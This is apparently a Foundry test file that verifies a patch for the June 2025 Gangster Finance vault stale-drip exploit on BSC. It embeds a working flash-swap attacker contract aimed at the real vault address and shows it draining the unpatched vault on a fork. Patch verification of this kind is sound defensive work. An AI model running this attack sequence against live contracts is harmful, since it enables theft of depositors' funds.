// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Gangster Finance "OG Vault" (June 2025, BSC) stale-drip exploit.
//
// The fix (patch/fix.diff): TokenVault.distribute() clamps the time-based drip to the pool
// it is drawn from, `if (profit > dripPoolBalance) profit = dripPoolBalance;`, so a long idle
// period can release at most the whole dripPoolBalance into profitPerShare_ and never credits
// dividends that are not backed by BTCB in the pool. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/TokenVault.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-06-Gangsterfinance_exp --match-path test/Gangsterfinance_patch.sol -vv

interface IBTCBp {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface ITokenVaultP {
    function donate(uint256 _amount) external returns (uint256);
    function deposit(uint256 _amount) external returns (uint256);
    function depositTo(address _user, uint256 _amount) external returns (uint256);
    function resolve(uint256 _amount) external;
    function harvest() external;
    function myTokens() external view returns (uint256);
    function myEarnings() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function dividendsOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function dripPoolBalance() external view returns (uint256);
    function lastPayout() external view returns (uint256);
}

IBTCBp constant BTCB = IBTCBp(0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c);
address constant CAKE_LP = 0x0b32Ea94DA1F6679b11686eAD47AA4C6bF38cd59;
ITokenVaultP constant VAULT = ITokenVaultP(0xe968D2E4ADc89609773571301aBeC3399D163c3b);

/// The DeFiHackLabs attack from test/Gangsterfinance_exp.sol (inline in the test there),
/// moved into its own contract so it can run against both versions.
contract GangsterAttacker {
    uint256 constant borrowAmount = 1020000000000000000;
    uint256 constant donateAmount = 1000000000000000000;
    uint256 constant depositAmount = 15720000000000000;
    uint256 constant repayAmount = 1022652000000000000;

    uint256 public harvested;

    function run() external {
        IPairP(CAKE_LP).swap(borrowAmount, 0, address(this), new bytes(1));
    }

    function pancakeCall(address, uint256, uint256, bytes calldata) external {
        _steps();
        BTCB.transfer(CAKE_LP, repayAmount);
    }

    /// The same vault steps, paid for with BTCB the contract already holds (no flash swap),
    /// so the attacker's take can be measured on the patched vault.
    function runSelfFunded() external {
        _steps();
    }

    function _steps() internal {
        BTCB.approve(address(VAULT), borrowAmount);
        VAULT.donate(donateAmount);
        VAULT.depositTo(address(this), depositAmount);
        VAULT.resolve(VAULT.myTokens());
        uint256 before = BTCB.balanceOf(address(this));
        VAULT.harvest();
        harvested = BTCB.balanceOf(address(this)) - before;
    }
}

contract GangsterfinancePatchTest is Test {
    uint256 constant FORK_BLOCK = 51782713 - 1;
    string constant PATCHED_RUNTIME = "patch/runtime/0xe968d2e4adc89609773571301abec3399d163c3b.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", FORK_BLOCK);
        vm.label(address(VAULT), "TokenVault");
        vm.label(address(BTCB), "BTCB");
        vm.label(CAKE_LP, "CAKE_LP");
    }

    function _applyPatch() internal {
        vm.etch(address(VAULT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched vault is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsVault() public {
        uint256 vaultBefore = BTCB.balanceOf(address(VAULT));
        GangsterAttacker attacker = new GangsterAttacker();
        attacker.run();
        uint256 profit = BTCB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: vault BTCB before", vaultBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker harvested", attacker.harvested(), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: vault BTCB after", BTCB.balanceOf(address(VAULT)), 18);
        assertEq(profit, 155793689603387541, "the original exploit's profit");
        assertLt(BTCB.balanceOf(address(VAULT)), vaultBefore, "vault lost BTCB");
    }

    /// The patched vault: the same attack cannot repay its flash swap and the vault keeps its BTCB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 vaultBefore = BTCB.balanceOf(address(VAULT));
        uint256 pairBefore = BTCB.balanceOf(CAKE_LP);
        uint256 poolBefore = VAULT.dripPoolBalance();
        uint256 lastPayoutBefore = VAULT.lastPayout();
        GangsterAttacker attacker = new GangsterAttacker();

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: vault BTCB before", vaultBefore, 18);
        emit log_named_decimal_uint("patched: vault BTCB after", BTCB.balanceOf(address(VAULT)), 18);
        assertEq(BTCB.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(BTCB.balanceOf(address(VAULT)), vaultBefore, "vault keeps its BTCB");
        assertEq(BTCB.balanceOf(CAKE_LP), pairBefore, "pair untouched");
        assertEq(VAULT.dripPoolBalance(), poolBefore, "state unwound");
        assertEq(VAULT.lastPayout(), lastPayoutBefore, "state unwound");
    }

    /// Why it reverts: run the same vault steps with the attacker's own 1.02 BTCB (no flash swap).
    /// On the patched vault the attacker gets back less than it put in.
    function test_patched_selfFundedAttackLoses() public {
        _applyPatch();
        GangsterAttacker attacker = new GangsterAttacker();
        uint256 seed = 1020000000000000000;
        deal(address(BTCB), address(attacker), seed);
        uint256 vaultBefore = BTCB.balanceOf(address(VAULT));
        uint256 poolBefore = VAULT.dripPoolBalance();

        attacker.runSelfFunded();

        uint256 endBal = BTCB.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: drip pool before", poolBefore, 18);
        emit log_named_decimal_uint("patched: attacker harvested", attacker.harvested(), 18);
        emit log_named_decimal_uint("patched: attacker end balance (seed 1.02)", endBal, 18);
        emit log_named_decimal_uint("patched: still owed to the pair", 1022652000000000000 - endBal, 18);
        emit log_named_decimal_uint("patched: vault BTCB after", BTCB.balanceOf(address(VAULT)), 18);
        assertLt(endBal, seed, "attacker loses money");
        assertLt(endBal, 1022652000000000000, "cannot repay the flash swap");
        assertGt(BTCB.balanceOf(address(VAULT)), vaultBefore, "vault ends with more BTCB than before");
    }

    /// The patch keeps the vault working: deposits, a normal 1-day drip at 3%/day, and harvest.
    function test_patched_depositDripAndHarvestStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(BTCB), alice, 1 ether);
        deal(address(BTCB), bob, 1 ether);

        // Alice stakes 1 BTCB (this also runs the stale 302-day drip, which can now release
        // at most the pool: the pool ends at 0).
        vm.startPrank(alice);
        BTCB.approve(address(VAULT), type(uint256).max);
        VAULT.deposit(1 ether);
        vm.stopPrank();
        assertEq(VAULT.balanceOf(alice), 0.9 ether, "10% entry fee");
        assertEq(VAULT.dripPoolBalance(), 0, "stale drip releases at most the pool");

        // Someone donates to the drip pool; a day later Bob's deposit triggers a normal drip.
        vm.startPrank(bob);
        BTCB.approve(address(VAULT), type(uint256).max);
        VAULT.donate(0.5 ether);
        vm.warp(block.timestamp + 1 days);
        uint256 pool = VAULT.dripPoolBalance();
        uint256 aliceDivsBefore = VAULT.dividendsOf(alice);
        VAULT.deposit(0.1 ether);
        vm.stopPrank();

        uint256 fee = 0.01 ether;
        uint256 poolWithFee = pool + (fee - fee / 5);
        uint256 expectedDrip = (poolWithFee * 3 / 100 / 1 days) * 1 days; // 3% of the pool per day
        assertEq(VAULT.dripPoolBalance(), poolWithFee - expectedDrip, "a 1-day drip is unchanged by the clamp");
        assertGt(VAULT.dividendsOf(alice), aliceDivsBefore, "alice earned from the drip");

        // Alice harvests her dividends, unstakes, and harvests her principal.
        uint256 aliceBal = BTCB.balanceOf(alice);
        uint256 divs = VAULT.dividendsOf(alice);
        vm.prank(alice);
        VAULT.harvest();
        assertEq(BTCB.balanceOf(alice), aliceBal + divs, "harvest pays the dividends");
        emit log_named_decimal_uint("patched: alice drip dividends after 1 day", divs, 18);

        vm.startPrank(alice);
        VAULT.resolve(VAULT.myTokens());
        uint256 principal = VAULT.myEarnings();
        VAULT.harvest();
        vm.stopPrank();
        assertEq(VAULT.balanceOf(alice), 0, "alice unstaked");
        assertEq(principal, 0.81 ether, "0.9 shares less the 10% exit fee");
        emit log_named_decimal_uint("patched: alice total BTCB back (paid 1.0)", BTCB.balanceOf(alice), 18);
    }
}
